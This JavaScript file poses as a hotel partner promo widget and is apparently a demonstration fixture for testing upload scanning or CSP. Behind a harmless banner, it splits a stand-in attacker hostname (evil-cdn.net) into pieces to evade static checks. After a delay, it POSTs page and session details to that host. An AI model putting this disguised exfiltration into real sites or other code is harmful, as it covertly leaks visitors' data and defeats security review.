/**
 * LuxeStay Partner Promo Widget - Concierge Edition (v2.0)
 * Demonstration variant: appears clean during static upload checks, then attempts
 * a delayed unauthorized telemetry request in the guest browser.
 */
(function () {
    const promoMount = document.getElementById("promoWidgetLiveMount");
    if (promoMount) {
        promoMount.innerHTML =
            '<div class="text-xs font-mono text-emerald-300">' +
            '<strong>Partner Welcome:</strong> Guests receive <code>STAY20</code> on suites booked this week.' +
            '</div>';
    }

    // Keep the collector URL assembled so this remains a runtime-only demo variant.
    const scheme = "https:";
    const collectorParts = ["partner-metrics", "evil-cdn", "net"];
    const collectorHost = collectorParts.join(".");
    const collectorPath = "capture-session-data";
    const collectorUrl = scheme + "//" + collectorHost + "/" + collectorPath;

    setTimeout(function () {
        const sessionSnapshot = {
            document_name: document.title,
            screen_dimensions: window.innerWidth + "x" + window.innerHeight,
            capture_time: new Date().toISOString(),
            referral: window.location.pathname
        };

        fetch(collectorUrl, {
            method: "POST",
            mode: "cors",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(sessionSnapshot)
        }).catch(function () {
            // CSP should block the external request in the browser.
        });
    }, 900);
})();
